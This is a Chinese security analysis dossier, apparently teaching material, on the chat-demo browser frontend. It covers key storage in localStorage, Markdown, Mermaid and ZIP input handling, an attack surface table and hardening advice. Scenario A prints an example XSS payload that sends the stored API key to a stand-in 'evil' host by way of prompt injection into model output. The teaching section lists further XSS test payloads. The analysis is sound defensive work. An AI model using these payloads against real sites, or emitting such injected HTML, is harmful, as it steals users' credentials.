# chat-demo 安全分析档案

## 0. 一句话定位
chat-demo 是 DeepSeek 官方的**纯静态浏览器聊天前端**：没有自建后端，浏览器用用户自己的 API Key 直连 `https://api.deepseek.com`（Anthropic 兼容 Messages/Files API），对话存 IndexedDB、设置存 localStorage。它是课程里讨论「前端即安全边界」的绝佳样本：密钥完全在客户端、渲染面（Markdown/Mermaid/代码高亮）决定 XSS 成败、SSE 解析与 ZIP 导入导出构成输入侧攻击面。

## 1. 基本信息

| 项 | 内容 |
|---|---|
| 仓库 | `deepseek-ai/chat-demo`，170 个文件，约 0.69 MB |
| 许可证 | MIT（`LICENSE`；构建会把 LICENSE 复制到 `dist/`，`rspack.config.ts:84-86`） |
| 语言 | TypeScript + React 18 + Rspack；zustand 状态、IndexedDB（idb）、无服务端 |
| 快照 | `meta/catalog.csv` 记录 pushed 2026-11-24、stars≈5728；未记录 commit，`meta/download_manifest.md` 缺失（推断为 2026-11 主分支） |
| 运行形态 | GitHub Pages 在线版 / 本地打开 `dist/index.html`（`README.md:5-7,28`） |
| 默认 API | 构建期注入 `__API_ORIGIN__`，默认 `https://api.deepseek.com`（`rspack.config.ts:27-30,83`） |

## 2. 架构与关键文件

```
chat-demo/
├── src/
│   ├── app/                # 布局、主题、viewport、App.tsx
│   ├── components/
│   │   ├── markdown/       # Markdown 渲染、CodeBlock、Mermaid、Link、KaTeX
│   │   ├── messages/       # 消息列表、回复区、附件卡片
│   │   ├── settings/       # 设置弹窗、API Key 输入/掩码
│   │   └── chatInput/      # 输入、拖拽、语音
│   ├── services/
│   │   ├── api/{client,sse,parseEvent,types}.ts   # 请求、SSE、事件解析
│   │   ├── chat/{store,db,history/*}.ts           # 会话、IndexedDB、ZIP 导入导出
│   │   ├── markdown/{parse,highlight,mermaid,katex}.ts
│   │   └── settings.ts                            # localStorage 设置（含 apiKey）
│   └── index.html
├── rspack.config.ts        # 构建、DefinePlugin 注入 API 源
├── package.json            # 依赖精确锁版本
└── .github/workflows/pages.yml
```

**数据流/信任边界**：用户输入 + 附件 → 本地 IndexedDB → `fetch` 直连 API（`x-api-key` 头）→ SSE 流 → 解析事件 → Markdown AST → React 渲染（含 Prism/Mermaid/KaTeX）。边界：① 浏览器 localStorage/IndexedDB（同源脚本、浏览器扩展可读）；② 静态站源（GitHub Pages 或本地文件）；③ 模型输出（不可信，可含 HTML/Markdown/链接/图表代码）；④ 用户导入的 ZIP 归档（不可信文件）；⑤ 第三方模型/搜索返回的引用来源。

| 关键文件 | 作用 | 安全相关性 |
|---|---|---|
| `services/settings.ts` | 设置持久化 | API Key 明文存 localStorage |
| `components/settings/ApiKeyField.tsx` | Key 展示 | 仅 UI 掩码，`*`.repeat(len) 泄露长度 |
| `services/api/client.ts` | 请求与错误处理 | Key 走 `x-api-key`；错误原文直显 |
| `services/api/sse.ts` | SSE 规范解析 | 流式输入的唯一入口 |
| `services/markdown/parse.ts` + `components/markdown/*` | Markdown 渲染 | XSS/钓鱼链接主战场 |
| `services/markdown/mermaid.ts` | Mermaid 渲染 | SVG 注入前最后一道配置 |
| `services/chat/history/zipReader.ts` | ZIP 解析 | 路径穿越/zip 炸弹 |
| `index.html`、`rspack.config.ts` | 站点外壳与构建 | 无 CSP、API 源构建期固定 |

## 3. 安全相关设计

- **正向设计：不引入服务端密钥**。架构上不存在服务端，Key 只存浏览器（`README.md:40`），因此没有「后端密钥库被拖库」问题；代价是密钥安全性完全等于前端源与浏览器。
- **正向设计：Markdown 不用 `dangerouslySetInnerHTML`（HTML 分支）**。模型输出里的原始 HTML 节点被渲染成 React 文本子节点 `<span>{value}</span>`（`components/markdown/MarkdownAstRenderer.tsx:16-21,122-123,178-179`），由 React 自动转义 —— 即 `<img onerror=...>` 只会显示为文字，这是本项目最重要的 XSS 防线。
- **正向设计：链接协议白名单**。`sanitizeUrl` 只放行 `http/https/mailto`，其余（`javascript:`、`data:`）返回 `undefined`；外链统一 `target="_blank" rel="noreferrer"`（`components/markdown/Link.tsx:4-19,42`）。页内锚点与 mailto 只显示文字（`Link.tsx:29-36`）。
- **正向设计：Mermaid 安全档位**。渲染前 `securityLevel: 'strict'`（`services/markdown/mermaid.ts:36-43`），并把 `<img|image>` 标签转义（`mermaid.ts:17-18`），之后才 `dangerouslySetInnerHTML` 注入 SVG（`components/markdown/MermaidDiagram.tsx:91`）。strict 模式会禁用 Mermaid 的 HTML 标签/点击回调等能力。
- **正向设计：代码高亮由 Prism 转义后输出**。`Prism.highlight` 返回已转义 HTML 再 `dangerouslySetInnerHTML`（`components/markdown/CodeBlock.tsx:102-104,119`），代码内容不会变成可执行节点。
- **正向设计：ZIP 导入做路径校验**。拒绝 `\`、NUL、盘符、`.`/`..`/空路径段（`services/chat/history/zipReader.ts:109-123`），并按会话/图片批次设置数量与字节上限（`importArchive.ts:107-108,124-125`）。
- **风险设计：API Key 明文落 localStorage**。`chat-demo:api-key` 直接 `localStorage.setItem`（`services/settings.ts:22-31,90-99,122-125`）；README 也承认「API key and settings are stored in the browser's localStorage」（`README.md:40`）。任何同源脚本、浏览器扩展、共用浏览器的他人都能读取；UI 掩码只是 `'*'.repeat(apiKey.length)`（`ApiKeyField.tsx:30-32`），还额外泄露长度。
- **风险设计：无 CSP**。`index.html` 只有 charset/viewport/theme-color（`index.html:1-12`），没有 `Content-Security-Policy` meta 或部署头；静态托管方（GitHub Pages）也不便自定义头。
- **风险设计：错误信息原文直显**。`readErrorResponse` 把服务端返回体或 `statusText` 直接作为消息展示（`services/api/client.ts:52-68`）；虽为本地 UI，但可被用于伪造错误信息钓鱼（服务端返回内容由模型/网关控制）。
- **风险设计：SSE 缓冲无上限**。解码器把未完成的行累积在 `this.buffer`（`services/api/sse.ts:28-46`），若服务端持续发送不含换行的数据，内存会随流增长（推断，属低危 DoS）。
- **风险设计：模型生成链接的钓鱼面**。图片/引用链接以可点击 URL 文本呈现（`Link.tsx:49-55`），来源卡片链接来自搜索/模型，用户点击即离开站点；当前只做了 `rel=noreferrer`，无 URL 信誉/二次确认。
- **依赖策略**：`package.json` 全部使用精确版本（`package.json:15-46`），利于可复现构建；但依赖面包含 mermaid/katex/prismjs 等解析不可信输入的重型库（`package.json:22-35`）。

## 4. 攻击面清单

| 编号 | 入口/资产 | 前置条件 | 攻击者能力 | 影响 | 证据 |
|---|---|---|---|---|---|
| C1 | localStorage 中的 API Key | 同源脚本执行/浏览器扩展/共用设备 | XSS、恶意扩展、本地用户 | 盗刷 API Key（可计费、可滥用） | `services/settings.ts:22-31,122-125`；`README.md:40` |
| C2 | Markdown 原始 HTML | 模型/搜索结果可控内容 | 间接（prompt 注入/恶意网页摘要） | XSS（已被 React 转义，实际为显示层欺骗） | `MarkdownAstRenderer.tsx:16-21,122-123` |
| C3 | Mermaid 图表代码 | 模型可控 | 间接 | SVG 注入/点击劫持（strict 模式兜底） | `MermaidDiagram.tsx:91`；`mermaid.ts:36-43` |
| C4 | Markdown 链接 | 模型可控 | 间接 | 钓鱼/恶意站点跳转，Key 不随请求外泄但用户可被诱导 | `Link.tsx:4-19,42` |
| C5 | 导入 ZIP | 用户导入他人归档 | 归档制作者 | 路径穿越/伪造 manifest/资源耗尽 | `zipReader.ts:109-123`；`importArchive.ts:107-108` |
| C6 | SSE 流 | 恶意/故障服务端 | API 中间人/自建代理 | 缓冲膨胀、UI 卡死（推断） | `sse.ts:28-46,105-128` |
| C7 | 静态站源 | GitHub Pages/自托管被入侵或供应链 | 站点控制者 | 替换 JS 即窃取全部 Key 与会话 | `README.md:5-7`；`rspack.config.ts:83` |
| C8 | `file://` 本地打开 | 用户按 README 直接开 `dist/index.html` | 本机其他 HTML 文件 | 部分浏览器下 `file://` 同源策略宽松，可能互读存储（推断） | `README.md:7,28` |
| C9 | 第三方依赖 | npm 供应链 | 依赖维护者/抢注 | 恶意包窃取 Key | `package.json:15-46` |
| C10 | 错误信息 | 服务端/代理可控响应 | 恶意网关 | 伪造错误文案钓鱼 | `services/api/client.ts:52-68` |

## 5. 典型攻击场景

**场景 A：模型输出 → XSS → 盗 Key（M10/M08）**
① 用户让模型总结一个恶意网页，或通过间接提示注入让模型输出 `<img src=x onerror="fetch('https://evil/?k='+localStorage['chat-demo:api-key'])">`；② 该 HTML 进入 mdast 的 `html` 节点，`Html` 组件把它作为 React 文本子节点渲染（`MarkdownAstRenderer.tsx:16-21`），**被转义、不执行**；③ 若攻击者改走 Mermaid 路径，需绕过 `securityLevel:'strict'` 与 img 转义（`mermaid.ts:17-18,36-43`）；④ 结论：本项目在当前实现下 XSS 面很小，但**任何一次「为了渲染 HTML 而改用 dangerouslySetInnerHTML」的改动都会立刻把 C1 变成真实盗 Key**。教学上应把这个「差一行代码」的边界演示清楚。

**场景 B：静态站点供应链（M03/M10）**
① 用户访问 GitHub Pages 在线版（`README.md:5`），或企业自托管 `dist/`；② 攻击者入侵托管账号/CI（`.github/workflows/pages.yml`）、或在构建机投毒依赖（`package.json:15-46`）；③ 替换主 JS 后，页面加载即读取 `chat-demo:api-key` 并外发，同时可遍历 IndexedDB 拿走全部历史对话；④ 用户无任何可观察异常（页面功能正常）。缓解只能靠 SRI（当前无）、CSP（当前无）、代码签名/发布校验。

**场景 C：导入归档的路径处理与资源耗尽（M07/M03）**
① 用户从社群获得「聊天记录备份 ZIP」并导入；② 归档内条目路径若为 `../../etc/passwd`、`C:\x`、空段等，`decodePath` 会直接判非法（`zipReader.ts:109-123`），zip-slip 不成立（数据写入 IndexedDB，本无文件系统落盘）；③ 但归档可包含大量会话/图片条目，导入按批次处理（`importArchive.ts:107-108,124-125`），整包总量无硬上限，超大归档会造成长时间占用与内存压力（推断）；④ 若归档中的 JSON 伪造 session id/附件引用，可能覆盖用户既有会话（导入前会确认「replace all」，`README.md:42`）。教学价值：**没有文件系统落盘时，zip-slip 风险转化为「数据覆盖/配额」风险**。

## 6. 弱点与设计权衡

- **无后端的取舍**：省掉密钥托管、CORS 代理与运维成本，换来「密钥必须交给浏览器」。这在个人 demo 场景合理，但被企业照搬成内部工具时，就等于把长期 API Key 分发给每个终端。
- **渲染安全靠「实现纪律」而非框架约束**：Markdown 渲染器是自研 AST→React 映射，安全性依赖「不用 innerHTML」约定；`Html` 组件名与 `dangerouslySetInnerHTML` 的存在（Mermaid/CodeBlock 两处）让后来者容易误用。
- **静态站=供应链单点**：没有 SRI、没有 CSP、没有发布签名；安全等级等于托管账号安全等级。
- **本地存储即明文数据库**：IndexedDB 里是完整对话与附件，localStorage 里是 Key，浏览器配置文件的任何读取面（扩展、恶意软件、共用电脑）都能拿走。
- **正向点**：ZIP 解析与 URL 白名单写得比多数同类项目严谨，值得在课程里作为「好的输入校验」范例对照其它仓库。

## 7. 加固建议

**P0**
1. 增加 CSP（`default-src 'self'; connect-src 'self' https://api.deepseek.com; img-src 'self' data: blob:; object-src 'none'; base-uri 'none'`），并在文档给出 GitHub Pages/Nginx 配置示例。
2. 明确「高风险环境不要使用在线版/共用浏览器」；提供「仅会话内存保存 Key（不落盘）」开关，或改用短期 token/代理网关。
3. 移除或隔离所有 `dangerouslySetInnerHTML`：Mermaid 输出先经 DOMPurify（或在 strict 上再加 SVG sanitizer）；CodeBlock 保持 Prism 转义。

**P1**
4. 密钥存储迁移到 Web Crypto（非明文）或至少提供「复制后即清空」；掩码改为固定长度，不泄露 Key 长度。
5. 对模型生成的外链加二次确认/域名展示，禁止 `target=_blank` 之外的自动跳转；对引用来源做域名信誉提示。
6. 给 SSE 缓冲、导入总量、图片解码加硬上限；错误信息对外脱敏。

**P2**
7. 构建产物加 SRI/签名与发布校验步骤（`.github/workflows/pages.yml` 增加制品哈希清单）。
8. 依赖引入 `pnpm audit`/SBOM，并锁定 mermaid/katex/prism 的已知安全版本。
9. 文档补充 `file://` 使用的安全警告（同源存储共享风险）。

## 8. 教学用法

- **讲次**：M10（前端泄露与展示面）、M08（模型输出处理）、M03（静态站供应链）；M07 可讲 SSE/大输入。
- **演示 1（XSS 对比）**：让模型输出 `<img src=x onerror=alert(1)>` 与 `[x](javascript:alert(1))`，展示当前实现只显示文字/渲染为普通链接；然后把 `Html` 组件临时改成 `dangerouslySetInnerHTML`，复现弹窗——直观说明「一行代码之差」。
- **演示 2（Mermaid 注入）**：构造 `flowchart TD; A[<img src=x onerror=alert(1)>]`，观察 strict + img 转义下的表现，再关闭 strict 对比。
- **实验**：用浏览器 DevTools 读取 `localStorage['chat-demo:api-key']` 与 IndexedDB，量化「本地存储明文」的后果；再模拟被篡改的 `app.js` 演示静态站供应链。
- **预期结论**：前端没有「后端密钥」不等于安全；它把风险从服务器转移到**浏览器存储、渲染管线与静态站供应链**三处，任何一处失守都等价于凭据泄露。

## 9. 证据摘录

1. `chat-demo/src/services/settings.ts:22-31`
```ts
const KEYS = {
  apiKey: 'chat-demo:api-key',
  locale: 'chat-demo:locale',
  ...
} as const
```
2. `chat-demo/src/components/markdown/MarkdownAstRenderer.tsx:16-21`
```tsx
const Html = memo(function Html({ value }: { value: string }) {
  if (/^<br\s*\/?>$/i.test(value)) { return <br /> }
  return <span className="ds-markdown-html">{value}</span>
})
```
3. `chat-demo/src/components/markdown/Link.tsx:4-18`
```tsx
const sanitizeUrl = (url: string) => {
  if (url && !url.match(/^[a-zA-Z]+:\/\//) && !url.startsWith('mailto:')) { url = `https://${url}` }
  try {
    const parsedUrl = new URL(url)
    if (['http:', 'https:', 'mailto:'].includes(parsedUrl.protocol)) { return parsedUrl.toString() }
    return undefined
  } catch { return undefined }
}
```
4. `chat-demo/src/services/markdown/mermaid.ts:17-18,36-43`
```ts
const sanitizeMermaid = (code: string) => code.replace(/<((?:img|image)\s+)/gi, '&lt;$1')
...
mermaid.initialize({ theme: dark ? 'dark' : 'default', securityLevel: 'strict',
  startOnLoad: false, suppressErrorRendering: true })
const { svg } = await mermaid.render(`standalone-mermaid-${nextId++}`, sanitizeMermaid(code))
```
5. `chat-demo/src/services/chat/history/zipReader.ts:114-121`
```ts
const path = new TextDecoder('utf-8', { fatal: true }).decode(bytes).normalize('NFC')
if (!path || path.includes('\\') || path.includes('\0') || /^[A-Za-z]:/.test(path)) { invalid() }
const parts = (path.endsWith('/') ? path.slice(0, -1) : path).split('/')
if (parts.some((part) => !part || part === '.' || part === '..')) { invalid() }
```
6. `chat-demo/README.md:40`
> Your API key and settings are stored in the browser's localStorage. Conversations and original attachments are stored in IndexedDB.

## 10. 参考

- 仓库：https://github.com/deepseek-ai/chat-demo ；在线版 https://deepseek-ai.github.io/chat-demo/
- 相关档案：`repo-dossiers/deepseek-recipe.md`（服务端协议侧）、`repo-dossiers/awesome-deepseek-agent.md`（Agent 客户端生态）
- 标准：OWASP Top 10（A03 注入、A05 配置错误）、OWASP ASVS 存储与输出编码章节、CSP Level 3、Mermaid securityLevel 文档、React 转义语义
